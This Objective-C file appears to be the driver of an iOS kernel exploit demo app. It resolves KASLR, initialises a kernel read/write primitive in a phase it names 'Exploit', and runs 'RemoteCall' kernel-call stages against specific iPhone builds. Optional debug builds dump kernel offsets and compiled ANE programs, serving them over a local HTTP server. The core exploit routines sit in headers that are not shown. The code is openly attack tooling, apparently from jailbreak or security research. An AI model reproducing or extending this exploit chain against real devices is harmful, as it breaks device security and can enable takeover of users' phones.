#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "krw_private.h"
#if defined(KRW_A14_DUMP_HWX) && KRW_A14_DUMP_HWX
#import "demo_http_server.h"
#endif
#import "rc_compat.h"
#import "remotecall.h"

static NSMutableString *gDemoLogBuffer;
static NSLock *gDemoLogLock;

static void DemoLogEnsure(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gDemoLogBuffer = [NSMutableString string];
        gDemoLogLock = [NSLock new];
    });
}

BOOL DemoShouldSuspendOnDone(void)
{
#if (defined(KRW_A14_DUMP_OFFSETS) && KRW_A14_DUMP_OFFSETS) || \
    (defined(KRW_A14_DUMP_HWX) && KRW_A14_DUMP_HWX)
    // Keep the app foregrounded after Done so the in-app log stays readable
    // and the dumped files can be retrieved via Files/Finder sharing.
    return NO;
#else
    return YES;
#endif
}

NSString *DemoLogContents(void)
{
    DemoLogEnsure();
    [gDemoLogLock lock];
    NSString *copy = [gDemoLogBuffer copy];
    [gDemoLogLock unlock];
    return copy ?: @"";
}

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);

    // Mirror into an in-memory buffer so the UI can display and copy the log.
    DemoLogEnsure();
    [gDemoLogLock lock];
    [gDemoLogBuffer appendString:line];
    [gDemoLogBuffer appendString:@"\n"];
    [gDemoLogLock unlock];
    dispatch_async(dispatch_get_main_queue(), ^{
        [NSNotificationCenter.defaultCenter
            postNotificationName:@"DemoLogUpdated" object:nil];
    });

    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:
                    @"KRW cleanup after initialization failure failed: %@",
                    krw_last_error()]);
            }
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

#if defined(KRW_A14_DUMP_HWX) && KRW_A14_DUMP_HWX
        // HWX carrier bring-up: with the A14 clone transport live, compile
        // every carrier template for the device architecture on device and
        // write the input + compiled HWX programs into Documents/hwx_dump so
        // the real H-generation carrier set can be recovered. Build with
        // -DKRW_A14_DUMP_HWX=1. Files are retrievable via Finder file sharing.
        if (target == RCDemoTargetA14_24A5390f) {
            NSString *dumpDir = [NSHomeDirectory()
                stringByAppendingPathComponent:@"Documents/hwx_dump"];
            DemoLog([NSString stringWithFormat:
                @"A14HWX: dumping compiled carriers to %@", dumpDir]);
            int dumpStatus = krw_dump_compiled_hwx(dumpDir.UTF8String);
            if (dumpStatus != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:
                    @"A14HWX: dump failed: %@", krw_last_error()]);
            } else {
                DemoLog(@"A14HWX: dump complete (see manifest.txt in "
                        @"Documents/hwx_dump via Files/Finder sharing)");
            }

            // Characterize the zero-redirect load verdict on this ANE
            // generation (expected: the h13 zero completes; A14 currently
            // rejects it with 0x10004). Logs code/underlying/stage.
            krw_probe_zero_fault();

            // Also serve the dump over HTTP so a PC on the same Wi-Fi can
            // grab the files directly, without Finder/Files.
            NSError *httpError = nil;
            NSString *url = [[DemoHTTPServer sharedServer]
                startOnPort:8080
              rootDirectory:dumpDir
                logProvider:^NSString *{ return DemoLogContents(); }
                      error:&httpError];
            if (url) {
                DemoLog([NSString stringWithFormat:
                    @"A14HWX: file server up — open %@ on your PC "
                    @"(same Wi-Fi). /log serves this log.", url]);
            } else {
                DemoLog([NSString stringWithFormat:
                    @"A14HWX: file server failed: %@",
                    httpError.localizedDescription ?: @"unknown"]);
            }
        }
#endif

#if defined(KRW_A14_DUMP_OFFSETS) && KRW_A14_DUMP_OFFSETS
        // Read-only offset bring-up: with the A14 carrier live, derive the
        // real 24A5390f kernel offsets on device instead of guessing them
        // statically. Safe (no writes). Build with -DKRW_A14_DUMP_OFFSETS=1.
        if (target == RCDemoTargetA14_24A5390f) {
            krw_duo_dump_a14_offsets(^(NSString *line) { DemoLog(line); });
        }
#endif

        // A14 (iPhone13,2 / 24A5390f): krw_init now derives the carrier, which
        // is the end-to-end result this build can prove today. The Duo
        // RemoteCall offset table for 24A5390f must still be derived from the
        // exact kernelcache and verified on device (see offsets_24a94425.h,
        // KRW_A14_24A5390F_VERIFIED). Until it is, skip RemoteCall instead of
        // driving it with an unverified table, which would panic the kernel.
        if (target == RCDemoTargetA14_24A5390f &&
            !krw_duo_remotecall_milestone_is_supported()) {
            DemoLog(@"A14 krw_init succeeded; RemoteCall skipped "
                    @"(24A5390f offset table not yet verified)");
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@",
                    krw_last_error()]);
                report(DemoPhaseFailed);
                return;
            }
            report(DemoPhaseDone);
            return;
        }

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446 ||
            target == RCDemoTargetA14_24A5390f;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        // Demo suspends and exits after Done. Restore the socket's six kernel
        // queue words before that exit; closing the live socket cannot do it.
        if (x1RemoteCall && krw_duo_worker_io_quarantined()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe worker");
            passed = NO;
        } else {
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@",
                    krw_last_error()]);
                passed = NO;
            }
        }
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
